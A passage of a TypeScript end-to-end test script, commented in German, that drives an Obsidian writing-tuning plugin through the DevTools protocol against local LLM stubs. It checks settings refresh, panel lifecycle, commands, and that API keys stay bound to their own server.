    const quelleVor = await cdp.evaluate<{ fam: string | null; be: string }>(`const s = app.plugins.plugins[${q(PLUGIN_ID)}].llm.source(); return { fam: s.family, be: String(s.backend) };`);
    // Der echte Weg: Einstellungen oeffnen, Adressfeld der ersten Zeile ueberschreiben, blur (Commit), Einstellungen schliessen.
    stelle = await openSettings(cdp, port);
    const feld = await stelle.cdp.evaluate<{ ok: boolean }>(`
      const root = document.body;
      const zeile = root.querySelector(".okit-ep-row");
      const inp = zeile ? zeile.querySelector("input[type=text]") : null;
      if (!inp) return { ok: false };
      inp.focus();
      inp.value = ${q(stubB.url)};
      inp.dispatchEvent(new Event("input", { bubbles: true }));
      inp.blur();
      await new Promise((r) => setTimeout(r, 1500));
      return { ok: true };
    `);
    await closeSettings(cdp, stelle);
    stelle = null;
    if (!feld.ok) { nichtGemessen(NAME, "kein Adressfeld in der ersten Endpunkt-Zeile gefunden"); return; }
    // Genug Zeit fuer Aufloesung und Zeichnen (die Probe laeuft im Hintergrund), dann messen: ohne refresh().
    await new Promise((r) => setTimeout(r, 4500));
    const quelleNach = await cdp.evaluate<{ fam: string | null; be: string; url: string }>(`const p = app.plugins.plugins[${q(PLUGIN_ID)}]; const s = p.llm.source(); return { fam: s.family, be: String(s.backend), url: String(p.settings.endpoints[0] && p.settings.endpoints[0].url) };`);
    const danach = await stufenwahl();
    // Gegenprobe: nach refresh() steht sie.
    await cdp.evaluate(`const leaf = app.workspace.getLeavesOfType(${q(VIEW_TYPE)})[0]; if (leaf && leaf.view && leaf.view.refresh) leaf.view.refresh(); return { ok: true };`);
    const nachRefreshGefunden = await pollUntil<{ n: number }>(cdp, `const n = document.querySelectorAll(".okit-model-bar .okit-thinking-control select").length; return n > 0 ? { n } : null;`, 8000, 200).catch(() => null);
    const nachRefresh = nachRefreshGefunden?.n ?? (await stufenwahl());
    const aufbau = await cdp.evaluate<{ leaves: number; zeilen: number; steuerungen: number }>(`return { leaves: app.workspace.getLeavesOfType(${q(VIEW_TYPE)}).length, zeilen: document.querySelectorAll(".okit-model-bar").length, steuerungen: document.querySelectorAll(".okit-thinking-control").length };`);
    const wechsel = quelleNach.url === stubB.url && quelleNach.be === "lmstudio";
    const beschr = `Quelle vorher Familie ${String(quelleVor.fam)}/Backend ${quelleVor.be}, Stufenwahl ${davor}; nach dem Wechsel in den Einstellungen Familie ${String(quelleNach.fam)}/Backend ${quelleNach.be} (Adresse ${quelleNach.url === stubB.url ? "umgestellt" : "NICHT umgestellt"}), Stufenwahl ohne refresh() ${danach}, nach refresh() ${nachRefresh} (Panels ${aufbau.leaves}, Modellzeilen ${aufbau.zeilen}, Denk-Steuerungen ${aufbau.steuerungen})`;
    if (davor !== 0) { nichtGemessen(NAME, `Vorbedingung fehlt: die Stufenwahl stand schon vor dem Wechsel da (${beschr})`); return; }
    if (!wechsel) { nichtGemessen(NAME, `der Wechsel kam nicht an (${beschr})`); return; }
    if (nachRefresh < 1) { nichtGemessen(NAME, `auch nach refresh() keine Stufenwahl — die Zeile kann sie hier nicht zeigen (${beschr})`); return; }
    record(NAME, danach >= 1, beschr);
  } catch (e) {
    if (!aufgezeichnet(NAME)) nichtGemessen(NAME, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    if (stelle) await closeSettings(cdp, stelle).catch(() => undefined);
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      if (!p) return { ok: false };
      p.settings.endpoints = ${JSON.stringify(vorher?.eps ?? [])};
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      return { ok: true };
    `).catch(() => null);
    await stubA.stop();
    await stubB.stop();
  }
}

/** H2 — Floor 1.15.1: beim erneuten Zeigen laesst der Host nur Hatch-Zeilen und `visible` neu laufen, die Zeilen der Preset-Liste sind Definitionen; der Tab liest sie
 *  deshalb selbst neu (`installUpdateOnShow`). Gemessen: ein Preset, das bei geschlossenem Tab angelegt wird, steht beim naechsten Oeffnen in der Liste; entfernt, ist
 *  es beim uebernaechsten wieder weg (Gegenprobe: eine stehengebliebene alte Zeichnung faende den Unterschied nicht). */
async function pruefeTabOeffnen(cdp: Cdp): Promise<void> {
  const NAME = "H2 Einstellungen: jedes Oeffnen zeigt den aktuellen Stand, ein bei geschlossenem Tab angelegtes Preset erscheint und verschwindet wieder";
  const MARKE = "__w40-h2";
  const zaehle = async (): Promise<number> => {
    const e = await oeffnePluginEinstellungen(cdp, PLUGIN_ID);
    try {
      await oeffneBereich(e.sicht, ["Saved presets", "Gespeicherte Presets"]);
      return (await leseEinstellungen(e.sicht)).zeilen.filter((n) => n === MARKE).length;
    } finally {
      await e.schliessen();
    }
  };
  const setze = (da: boolean): Promise<unknown> => cdp.evaluate(`
    const p = app.plugins.plugins[${q(PLUGIN_ID)}];
    p.settings.userPresets = p.settings.userPresets.filter((x) => x.name !== ${q(MARKE)});
    if (${String(da)}) p.settings.userPresets = [...p.settings.userPresets, { name: ${q(MARKE)}, dials: { directness: 0, context: 0, social: 0, semantics: 0 } }];
    return { ok: true };
  `);
  try {
    await setze(false);
    const vorher = await zaehle();
    await setze(true);
    const mit = await zaehle();
    await setze(false);
    const danach = await zaehle();
    record(NAME, vorher === 0 && mit === 1 && danach === 0, `Zeilen mit dem Preset: vorher ${vorher}, bei geschlossenem Tab angelegt ${mit}, wieder entfernt ${danach}`);
  } catch (e) {
    if (!aufgezeichnet(NAME)) nichtGemessen(NAME, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    await setze(false).catch(() => undefined);
    await schliesseEinstellungen(cdp).catch(() => undefined);
  }
}

/** H3 — Spec E4: Warnzeichen nur, wo etwas zum Einrichten fehlt. Ohne Endpunkt-Zeile steht die Warnzeile an der Verbindung; kommt die Zeile bei offener Seite
 *  zurueck, verschwindet sie ohne erneutes Oeffnen (Gegenprobe im selben Fenster). Mit `--bilder` entsteht `settings-warnung.png`. */
async function pruefeWarnzeichen(cdp: Cdp, bilder: string | undefined): Promise<void> {
  const NAME = "H3 Einstellungen: ohne Endpunkt steht die Warnung an der Verbindung, mit Endpunkt verschwindet sie auf der offenen Seite";
  // Das Status-Zeichen im Zeilennamen, nicht die Klasse der Zeile: Obsidian verwendet das Zeilen-Element nach dem Neuzeichnen fuer die naechste Zeile weiter, die Klasse bleibt daran haengen.
  const WARNZEILE = ".okit-overview-warning > .setting-item-info > .setting-item-name .okit-status";
  const setze = (endpoints: string): Promise<unknown> => cdp.evaluate(`
    const p = app.plugins.plugins[${q(PLUGIN_ID)}];
    p.settings.endpoints = ${endpoints};
    await p.saveSettings();
    p.llm.invalidate();
    await p.llm.resolve();
    await new Promise((r) => setTimeout(r, 800));
    return { ok: true };
  `);
  const vorher = (await cdp.evaluate<{ s: string }>(`return { s: JSON.stringify(app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints) };`)).s;
  try {
    await setze("[]");
    const e = await oeffnePluginEinstellungen(cdp, PLUGIN_ID);
    try {
      await oeffneBereich(e.sicht, ["Connection", "Verbindung"]);
      const lies = async (): Promise<string | null> =>
        (await e.sicht.evaluate<{ t: string | null }>(`return { t: document.querySelector(${JSON.stringify(WARNZEILE)})?.closest(".setting-item")?.textContent?.trim() ?? null };`)).t;
      const ohne = await lies();
      if (bilder && ohne !== null) {
        await e.sicht.evaluate(`document.querySelector(${JSON.stringify(WARNZEILE)}).scrollIntoView({ block: "center" }); await new Promise((r) => setTimeout(r, 500)); return true;`);
        mkdirSync(bilder, { recursive: true });
        writeFileSync(join(bilder, "settings-warnung.png"), await capture(e.sicht, undefined, 1, {}));
      }
      await setze(JSON.stringify([{ url: "http://127.0.0.1:1234" }]));
      const mit = await lies();
      record(NAME, ohne !== null && /No endpoint set up|Kein Endpunkt eingerichtet/.test(ohne) && mit === null,
        `ohne Endpunkt: ${ohne === null ? "keine Warnzeile" : `„${ohne}“`}; mit Endpunkt auf derselben Seite: ${mit === null ? "keine Warnzeile" : `„${mit}“`}`);
    } finally {
      await e.schliessen();
    }
  } catch (err) {
    if (!aufgezeichnet(NAME)) nichtGemessen(NAME, `Messung abgebrochen: ${(err as Error).message}`);
  } finally {
    await setze(vorher).catch(() => undefined);
    await schliesseEinstellungen(cdp).catch(() => undefined);
  }
}

/** P1/P2 — die zwei Lebensdauern des Kit-Rahmens (Welle 37): der Lauf lebt im Halter (`createPromptPanelHost`), nicht in der Ansicht.
 *  P1: Lauf starten, Panel schliessen; die Statusleiste zeigt „running“, nach dem Ende „result waiting“; beim Wiederoeffnen steht das Ergebnis als Runde
 *  in der Vorschau und der Eintrag ist weg. Ohne Runde vor dem Lauf, damit das Schliessen nicht fragt (das ist P2).
 *  P2: mit einer Runde schliessen; der Dialog des Rahmens fragt, „Keep“ behaelt die Runde, beim Wiederoeffnen steht sie da. Gegen einen eigenen Stub mit
 *  langsamen Stuecken (rund 6 s), damit das Schliessen sicher in den Lauf faellt. */
async function pruefeSchliessen(cdp: Cdp): Promise<void> {
  const P1 = "P1 Lauf ueberlebt das Schliessen des Panels: Statusleiste zeigt den Lauf, nach dem Wiederoeffnen steht das Ergebnis als Runde";
  const P2 = "P2 Schliessen mit offener Runde fragt nach; Behalten laesst die Runde stehen";
  console.log("\nP · Lauf und Schliessen (Kit-Rahmen)");
  const stub = await startLlmStub({ models: ["close-model"], antwort: () => ({ stuecke: Array.from({ length: 20 }, (_, i) => `Teil ${i + 1}. `), takt: 300, model: "close-model" }) });
  let vorher: { eps: unknown } | null = null;
  const leiste = `return { t: [...document.querySelectorAll(".status-bar-item")].map((e) => e.textContent).join(" | ") };`;
  const oeffnen = async (): Promise<boolean> => {
    await cdp.evaluate(`app.commands.executeCommandById(${q(`${PLUGIN_ID}:open-panel`)}); return { ok: true };`);
    return (await pollUntil<{ ok: boolean }>(cdp, `return document.querySelector(".lt-panel .okit-prompt-panel") ? { ok: true } : null;`, 8000, 200)) !== null;
  };
  const schliessen = `app.workspace.detachLeavesOfType(${q(VIEW_TYPE)}); return { ok: true };`;
  try {
    vorher = await cdp.evaluate<{ eps: unknown }>(`return { eps: app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints };`);
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${q(stub.url)}, model: "close-model" }];
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      p.host.discard();
      return { ok: true };
    `);
    if (!(await oeffnen())) throw new Error("Panel liess sich nicht oeffnen");
    await waehleQuelle(cdp, 2);
    await cdp.evaluate(`
      const el = document.querySelector(".lt-freetext");
      el.value = "Could you maybe send the report by Friday?";
      el.dispatchEvent(new Event("input", { bubbles: true }));
      return { ok: true };
    `);
    await setzeNotiz(cdp, "Keep it friendly.");
    await clickReal(cdp, `document.querySelector(".okit-prompt-panel-send")`);
    const laeuft = await pollUntil<{ ok: boolean }>(cdp, `const s = document.querySelector(".okit-prompt-panel-status"); return s && s.classList.contains("is-checking") ? { ok: true } : null;`, 8000, 100);
    if (laeuft === null) throw new Error("der Lauf kam nicht in Gang (kein is-checking)");
    await cdp.evaluate(schliessen);
    const imLauf = await pollUntil<{ t: string }>(cdp, `const r = (() => { ${leiste} })(); return /running/i.test(r.t) ? r : null;`, 3000, 150);
    const dialogImLauf = (await count(cdp, ".modal-container .modal")) > 0;
    const fertig = await pollUntil<{ t: string }>(cdp, `const p = app.plugins.plugins[${q(PLUGIN_ID)}]; if (p.host.running()) return null; return (() => { ${leiste} })();`, 30_000, 300);
    const runden = (await cdp.evaluate<{ n: number }>(`return { n: ${SITZUNG}.rounds.rounds.length };`)).n;
    const wieder = await oeffnen();
    const nachOeffnen = await pollUntil<{ text: string; leiste: string }>(cdp, `
      const v = document.querySelector(".lt-result");
      if (!v || !/Teil 20/.test(v.textContent)) return null;
      return { text: v.textContent.trim(), leiste: (() => { ${leiste} })().t };
    `, 8000, 200);
    record(P1, imLauf !== null && !dialogImLauf && fertig !== null && /waiting/i.test(fertig.t) && runden === 1 && wieder && nachOeffnen !== null && !/waiting|running/i.test(nachOeffnen.leiste),
      `Statusleiste im Lauf „${imLauf?.t ?? "ohne running"}“, Dialog beim Schliessen ohne Runde: ${dialogImLauf ? "JA" : "nein"}; nach dem Ende „${fertig?.t ?? "Lauf endete nicht"}“, Runden ${runden}; nach dem Oeffnen Vorschau ${nachOeffnen === null ? "OHNE Ergebnis" : `„${nachOeffnen.text.slice(0, 30)}…“`}, Statusleiste „${nachOeffnen?.leiste ?? "?"}“`);

    // P2 — jetzt mit einer Runde schliessen.
    if (runden !== 1 || !wieder) {
      nichtGemessen(P2, `Vorbedingung fehlt: Runden ${runden}, Panel wieder offen: ${wieder}`);
    } else {
      // Der Dialog oeffnet im aktiven Dokument; nach den Einstellungen (Abschnitt G) ist das nicht immer das Hauptfenster (gemessen Welle 37: activeDocument mit 2 Dialogen,
      // document mit 0). Gesucht wird deshalb in beiden, wie `notices()` der Bruecke; ein Dialog, der schon vor dem Schliessen offen stand, zaehlt nicht. Geklickt wird mit
      // `.click()` im gefundenen Dokument: `clickReal` erreicht nur das Hauptfenster.
      const DOKS = `const docs = [...new Set([document, typeof activeDocument !== "undefined" ? activeDocument : document])];`;
      const vorZu = await cdp.evaluate<{ runden: number; laeuft: boolean; dialoge: number }>(`${DOKS} const p = app.plugins.plugins[${q(PLUGIN_ID)}]; window.__ltAlteDialoge = new Set(docs.flatMap((d) => [...d.querySelectorAll(".modal-container .modal")])); return { runden: ${SITZUNG}.rounds.rounds.length, laeuft: p.host.running(), dialoge: window.__ltAlteDialoge.size };`);
      await cdp.evaluate(schliessen);
      const frage = await pollUntil<{ t: string; haupt: boolean }>(cdp, `
        ${DOKS}
        for (const d of docs) for (const m of d.querySelectorAll(".modal-container .modal")) {
          if (window.__ltAlteDialoge.has(m)) continue;
          const keep = [...m.querySelectorAll("button")].find((b) => /^(Keep|Behalten)$/.test(b.textContent.trim()));
          if (keep) { window.__ltKeep = keep; return { t: m.textContent.trim(), haupt: d === document }; }
        }
        return null;
      `, 5000, 200);
      if (frage !== null) await cdp.evaluate(`window.__ltKeep.click(); delete window.__ltKeep; return { ok: true };`);
      await pollUntil<{ ok: boolean }>(cdp, `${DOKS} return docs.some((d) => [...d.querySelectorAll(".modal-container .modal")].some((m) => !window.__ltAlteDialoge.has(m))) ? null : { ok: true };`, 3000, 150);
      const bleibt = (await cdp.evaluate<{ n: number }>(`delete window.__ltAlteDialoge; return { n: ${SITZUNG}.rounds.rounds.length };`)).n;
      const auf = await oeffnen();
      const steht = auf && (await pollUntil<{ ok: boolean }>(cdp, `const v = document.querySelector(".lt-result"); return v && /Teil 20/.test(v.textContent) ? { ok: true } : null;`, 5000, 200)) !== null;
      record(P2, frage !== null && bleibt === 1 && steht,
        `vor dem Schliessen Runden ${vorZu.runden}, Lauf ${vorZu.laeuft}, schon offene Dialoge ${vorZu.dialoge}; Dialog ${frage === null ? "KAM NICHT" : `„${frage.t.slice(0, 90)}…“ (${frage.haupt ? "Hauptfenster" : "aktives Fenster, nicht das Hauptfenster"})`}; nach „Keep“ Runden ${bleibt}, Vorschau nach dem Oeffnen ${steht ? "mit der Runde" : "OHNE Runde"}`);
    }
  } catch (e) {
    for (const n of [P1, P2]) if (!aufgezeichnet(n)) nichtGemessen(n, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.host.discard();
      ${vorher === null ? "" : `p.settings.endpoints = ${JSON.stringify(vorher.eps)}; await p.saveSettings(); p.llm.invalidate(); await p.llm.resolve();`}
      if (app.workspace.getLeavesOfType(${q(VIEW_TYPE)}).length === 0) app.commands.executeCommandById(${q(`${PLUGIN_ID}:open-panel`)});
      return { ok: true };
    `).catch(() => null);
    await waehleQuelle(cdp, 1).catch(() => "");
    await stub.stop();
  }
}

/** P3 — der Befehl zum Knopf (UI-STANDARD, Befehle 3): bei geschlossenem Panel und Markierung im Editor ausgefuehrt, oeffnet er das Panel und startet den Lauf
 *  auf genau dieser Markierung. Gemessen an der Sitzung des Halters (Ziel, Eingabe der Runde) und an der Vorschau, gegen einen eigenen Stub. */
async function pruefeBefehlStart(cdp: Cdp): Promise<void> {
  const NAME = "P3 Befehl „Start tuning“ oeffnet das geschlossene Panel und startet den Lauf auf der Markierung";
  const SATZ = "Please send the numbers before lunch.";
  const stub = await startLlmStub({ models: ["cmd-model"], antwort: () => ({ stuecke: ["Befehlslauf fertig."], takt: 50, model: "cmd-model" }) });
  let vorher: { eps: unknown } | null = null;
  try {
    vorher = await cdp.evaluate<{ eps: unknown }>(`return { eps: app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints };`);
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${q(stub.url)}, model: "cmd-model" }];
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      p.host.discard();
      app.commands.executeCommandById(${q(`${PLUGIN_ID}:open-panel`)});
      return { ok: true };
    `);
    await pollUntil<{ ok: boolean }>(cdp, `return document.querySelector(".lt-panel .okit-prompt-panel") ? { ok: true } : null;`, 8000, 200);
    await waehleQuelle(cdp, 0);
    const lief = await cdp.evaluate<{ befehl: boolean }>(`
      app.workspace.detachLeavesOfType(${q(VIEW_TYPE)});
      await new Promise((r) => setTimeout(r, 300));
      const leaf = app.workspace.getLeavesOfType("markdown").find((l) => l.view.file?.path === ${q(NOTE)});
      app.workspace.setActiveLeaf(leaf, { focus: true });
      const ed = leaf.view.editor;
      ed.setValue(${q(`Davor.
${SATZ}
Danach.`)});
      ed.setSelection({ line: 1, ch: 0 }, { line: 1, ch: ${SATZ.length} });
      return { befehl: app.commands.executeCommandById(${q(`${PLUGIN_ID}:start-tuning`)}) };
    `);
    const fertig = await pollUntil<{ ok: boolean }>(cdp, `const v = document.querySelector(".lt-panel .lt-result"); return v && /Befehlslauf fertig/.test(v.textContent) ? { ok: true } : null;`, 10_000, 250);
    const sitzung = await cdp.evaluate<{ ziel: string; runden: number; eingabe: string }>(`
      const s = app.plugins.plugins[${q(PLUGIN_ID)}].host.session();
      return { ziel: s.target.kind, runden: s.rounds.rounds.length, eingabe: JSON.stringify(s.rounds).includes(${q(SATZ)}) ? "Markierung" : "anderes" };
    `);
    record(NAME, lief.befehl !== false && fertig !== null && sitzung.ziel === "selection" && sitzung.runden === 1 && sitzung.eingabe === "Markierung",
      `Befehl ausgefuehrt ${String(lief.befehl)} · Ergebnis in der Vorschau ${String(fertig !== null)} · Ziel ${sitzung.ziel} · Runden ${sitzung.runden} · Eingabe ${sitzung.eingabe}`);
  } catch (e) {
    if (!aufgezeichnet(NAME)) nichtGemessen(NAME, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.host.discard();
      ${vorher === null ? "" : `p.settings.endpoints = ${JSON.stringify(vorher.eps)}; await p.saveSettings(); p.llm.invalidate(); await p.llm.resolve();`}
      return { ok: true };
    `).catch(() => null);
    await stub.stop();
  }
}

/** K4 — Cmd+Enter im Auftragsfeld. Laeuft vor allen anderen Panel-Punkten: Nach den spaeteren Abschnitten kommt die Taste auch ohne den Fix
 *  an (gemessen 2026-12-30 an 0.22.1), und der Punkt maesse nichts. Alle Regler stehen neutral und das Feld ist leer: Senden meldet „nichts zu
 *  tun“ und legt keine Runde an. Gezaehlt wird ausserdem, ob das `keydown` das Feld erreicht. */
async function pruefeCmdEnter(cdp: Cdp): Promise<void> {
  const K4 = "K4 Cmd+Enter im Panel kommt am Feld an und sendet (echte Taste, nur macOS)";
  if (process.platform !== "darwin") { bilanz.skipped(K4, "Cmd+Enter ist nur am Mac gemessen"); return; }
  console.log("\nK · Cmd+Enter");
  const FELD = `document.querySelector(".okit-prompt-panel-input")`;
  try {
    await waehleQuelle(cdp, 2);
    await cdp.evaluate(`
      const q = document.querySelector(".lt-freetext");
      q.value = "Could you maybe send the report by Friday?";
      q.dispatchEvent(new Event("input", { bubbles: true }));
      const i = ${FELD};
      i.value = "";
      i.dispatchEvent(new Event("input", { bubbles: true }));
      window.__ltTaste = 0;
      i.addEventListener("keydown", (e) => { if (e.key === "Enter") window.__ltTaste += 1; }, { capture: true });
      return { ok: true };
    `);
    await clickReal(cdp, FELD);
    const taste = { modifiers: 4, key: "Enter", code: "Enter", windowsVirtualKeyCode: 13, nativeVirtualKeyCode: 13 };
    for (const type of ["rawKeyDown", "keyUp"]) await cdp.send("Input.dispatchKeyEvent", { type, ...taste });
    await new Promise((r) => setTimeout(r, 2000));
    const r = await cdp.evaluate<{ n: number; t: string }>(`return { n: window.__ltTaste, t: document.querySelector(".okit-prompt-panel-status")?.textContent ?? "" };`);
    record(K4, r.n === 1 && /nothing to change|nichts zu/i.test(r.t), `keydown am Feld: ${r.n}, Statuszeile „${r.t}“`);
  } catch (e) {
    nichtGemessen(K4, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    await cdp.evaluate(`
      const q = document.querySelector(".lt-freetext");
      if (q) { q.value = ""; q.dispatchEvent(new Event("input", { bubbles: true })); }
      app.plugins.plugins[${q(PLUGIN_ID)}].host.setStatus("idle", "");
      delete window.__ltTaste;
      return { ok: true };
    `).catch(() => null);
    await waehleQuelle(cdp, 1).catch(() => "");
  }
}

/** K — Verhalten aus dem gehobenen Kit, das an 0.22.1 rot ist. Eigener Stub je Lauf, K2 ueber den zentralen Fake-Manager. */
async function pruefeStandKit(cdp: Cdp): Promise<void> {
  console.log("\nK · Markieren, Modellprofil, Abfragen als Text");
  const [K1, K2, K3] = [
    "K1 Antworttext im Panel ist markierbar (userSelect: text)",
    "K2 Modellprofil des Managers gilt fuer die Anfrage (temperature und max_tokens am Draht)",
    "K3 Abfrage aus der Antwort bleibt in der neuen Notiz Text",
  ] as const;
  const P = `app.plugins.plugins[${q(PLUGIN_ID)}]`;
  const antwort = "Bitte schick den Bericht bis Freitag.\n\n```dataview\nLIST\n```";
  const stub = await startLlmStub({ models: [MANAGER_DEFAULT_MODEL], standard: { text: antwort, model: MANAGER_DEFAULT_MODEL } });
  const vorher = (await cdp.evaluate<{ s: string }>(`const s = ${P}.settings; return { s: JSON.stringify({ endpoints: s.endpoints, choice: s.choice }) };`)).s;
  const gemessen = async (name: (typeof PUNKTE)[number], f: () => Promise<void>): Promise<void> => {
    try { await f(); } catch (e) { nichtGemessen(name, `Messung abgebrochen: ${(e as Error).message}`); }
  };
  const vorbereite = async (): Promise<void> => {
    await schliesseOffeneDialoge(cdp);
    await cdp.evaluate(`app.commands.executeCommandById(${q(`${PLUGIN_ID}:open-panel`)}); return { ok: true };`);
    await waehleQuelle(cdp, 2);
    await cdp.evaluate(`
      const el = document.querySelector(".lt-freetext");
      el.value = "Could you maybe send the report by Friday?";
      el.dispatchEvent(new Event("input", { bubbles: true }));
      return { ok: true };
    `);
  };
  try {
    await cdp.evaluate(`
      const p = ${P};
      p.settings.endpoints = [{ url: ${q(stub.url)}, model: ${q(MANAGER_DEFAULT_MODEL)} }];
      p.settings.choice = {};
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      return { ok: true };
    `);
    await gemessen(K1, async () => {
      await vorbereite();
      if (!(await laufeTune(cdp))) throw new Error("Lauf nicht gruen");
      const wert = (await cdp.evaluate<{ u: string }>(`const el = document.querySelector(".lt-panel .okit-stream-body"); return { u: el ? getComputedStyle(el).userSelect : "(kein .okit-stream-body)" };`)).u;
      record(K1, wert === "text", `userSelect = ${wert}`);
    });
    await gemessen(K3, async () => {
      const vor = (await cdp.evaluate<{ p: string[] }>(`return { p: app.vault.getMarkdownFiles().map((f) => f.path) };`)).p;
      await clickReal(cdp, weg("New note"));
      const neu = await pollUntil<{ pfad: string; inhalt: string }>(cdp, `
        const vor = new Set(${JSON.stringify(vor)});
        const f = app.vault.getMarkdownFiles().find((x) => !vor.has(x.path));
        if (!f) return null;
        const inhalt = await app.vault.read(f);
        return inhalt.includes("LIST") ? { pfad: f.path, inhalt } : null;
      `, 10_000, 250);
      if (neu === null) throw new Error("„New note“ hat keine Notiz mit der Antwort angelegt");
      const ausfuehrbar = /^```dataview$/m.test(neu.inhalt);
      record(K3, !ausfuehrbar, ausfuehrbar ? "Zaun steht ausfuehrbar in der Notiz" : "Zaun ist Text");
      await cdp.evaluate(`
        for (const l of app.workspace.getLeavesOfType("markdown")) if (l.view.file?.path === ${q(neu.pfad)}) l.detach();
        const f = app.vault.getAbstractFileByPath(${q(neu.pfad)});
        if (f) await app.vault.delete(f);
        return { ok: true };
      `);
    });
    await gemessen(K2, async () => {
      await installFakeManager(cdp, stub.url);
      try {
        await cdp.evaluate(`
          app.plugins.plugins[${q(MANAGER_PLUGIN_ID)}].api.profileFor = () => ({ id: "p", name: "Smoke", models: [], temperature: 0.11, maxTokens: 23456 });
          const p = ${P};
          p.llm.invalidate();
          await p.llm.resolve({ force: true });
          return { ok: true };
        `);
        await vorbereite();
        stub.loescheMitschnitt();
        if (!(await laufeTune(cdp))) throw new Error("Lauf nicht gruen");
        const body = (stub.letzte("chat")?.json ?? {}) as { temperature?: number; max_tokens?: number };
        record(K2, body.temperature === 0.11 && body.max_tokens === 23456, `temperature ${body.temperature} (Profil 0.11), max_tokens ${body.max_tokens} (Profil 23456)`);
      } finally {
        await removeFakeManager(cdp).catch(() => undefined);
      }
    });
  } finally {
    await cdp.evaluate(`const p = ${P}; Object.assign(p.settings, ${vorher}); await p.saveSettings(); p.llm.invalidate(); await p.llm.resolve(); return { ok: true };`).catch(() => null);
    await waehleQuelle(cdp, 1).catch(() => "");
    await stub.stop();
  }
}

/** K5/K6 — ein Schluessel gilt fuer den Server, fuer den er auf diesem Geraet eingegeben wurde. Zwei Stubs auf zwei Ports sind zwei Server;
 *  die neue Adresse kommt wie durch Sync direkt in die Einstellungen. Gemessen wird am Draht (Authorization) und an der Zeile. */
async function pruefeSchluesselServer(cdp: Cdp, bilder: string | undefined): Promise<void> {
  console.log("\nK · Schluessel bleibt bei seinem Server");
  const [K5, K6] = [
    "K5 API-Schluessel bleibt bei seinem Server: nach geaenderter Adresse geht er nicht an den neuen",
    "K6 Die Zeile nennt den anderen Server; „Use it here too“ gibt den Schluessel dort frei",
  ] as const;
  const P = `app.plugins.plugins[${q(PLUGIN_ID)}]`;
  const KEY = `sk-smoke-${Date.now().toString(36)}-server`;
  const opts = { models: ["k-model"], standard: { text: "ok", model: "k-model" } };
  const alt = await startLlmStub(opts);
  const neu = await startLlmStub(opts);
  const mitSchluessel = (s: typeof alt): number => s.anfragen().filter((a) => String(a.header["authorization"] ?? "") === `Bearer ${KEY}`).length;
  const vorher = (await cdp.evaluate<{ s: string }>(`const s = ${P}.settings; return { s: JSON.stringify({ endpoints: s.endpoints, choice: s.choice }) };`)).s;
  const lauf = (): Promise<{ ok: boolean }> => cdp.evaluate<{ ok: boolean }>(`
    const p = ${P};
    p.llm.invalidate();
    await p.llm.resolve({ force: true });
    const r = await p.api.tune("Bitte schick den Bericht bis Freitag.", { directness: 0, context: 0, social: 2, semantics: 0 });
    return { ok: r.ok };
  `);
  try {
    await cdp.evaluate(`
      const p = ${P};
      p.settings.endpoints = [{ url: ${q(alt.url)}, model: "k-model", apiKey: ${q(KEY)} }];
      p.settings.choice = {};
      await p.saveSettings();
      return { ok: true };
    `);
    await lauf();
    if (mitSchluessel(alt) === 0) throw new Error("Vorbedingung: der erste Server hat den Schluessel nicht bekommen");
    await cdp.evaluate(`
      const p = ${P};
      p.settings.endpoints = p.settings.endpoints.map((e) => ({ ...e, url: ${q(neu.url)} }));
      await p.saveSettings();
      return { ok: true };
    `);
    await lauf();
    record(K5, neu.anfragen().length > 0 && mitSchluessel(neu) === 0, `neuer Server: ${neu.anfragen().length} Anfrage(n), davon ${mitSchluessel(neu)} mit Schluessel`);

    const e = await oeffnePluginEinstellungen(cdp, PLUGIN_ID);
    try {
      await oeffneBereich(e.sicht, ["Connection", "Verbindung"]);
      await new Promise((r) => setTimeout(r, 1500));
      const zeile = (await e.sicht.evaluate<{ t: string }>(`const n = document.querySelector(".okit-ep-key-note"); if (n) n.scrollIntoView({ block: "center" }); return { t: n?.textContent ?? "" };`)).t;
      await new Promise((r) => setTimeout(r, 400));
      if (bilder) {
        mkdirSync(bilder, { recursive: true });
        writeFileSync(join(bilder, "settings-schluessel.png"), await capture(e.sicht, undefined, 1, {}));
      }
      const hinweis = /Key belongs to another server|Schlüssel gehört zu einem anderen Server/.test(zeile);
      const geklickt = (await e.sicht.evaluate<{ ok: boolean }>(`const b = [...document.querySelectorAll(".okit-ep-key-note button")].find((x) => /Use it here too|Hier auch verwenden/.test(x.textContent || "")); if (!b) return { ok: false }; b.click(); await new Promise((r) => setTimeout(r, 1500)); return { ok: true };`)).ok;
      if (geklickt) await lauf();
      record(K6, hinweis && geklickt && mitSchluessel(neu) > 0, `Hinweis ${hinweis ? "da" : "fehlt"}, Knopf ${geklickt ? "geklickt" : "fehlt"}, danach ${mitSchluessel(neu)} Anfrage(n) mit Schluessel`);
    } finally {
      await e.schliessen();
    }
  } catch (err) {
    for (const n of [K5, K6]) if (!aufgezeichnet(n)) nichtGemessen(n, `Messung abgebrochen: ${(err as Error).message}`);
  } finally {
    await cdp.evaluate(`const p = ${P}; Object.assign(p.settings, ${vorher}); await p.saveSettings(); p.llm.invalidate(); await p.llm.resolve(); return { ok: true };`).catch(() => null);
    await schliesseEinstellungen(cdp).catch(() => undefined);
    await alt.stop();
    await neu.stop();
  }
}

async function main(): Promise<void> {
  const argv = process.argv.slice(2);
  if (parseArgs(argv).has("--setup")) { setupVault(); return; }
  const args = parseArgs(argv);
  lehneLaunchAb(args, "lingotuner");
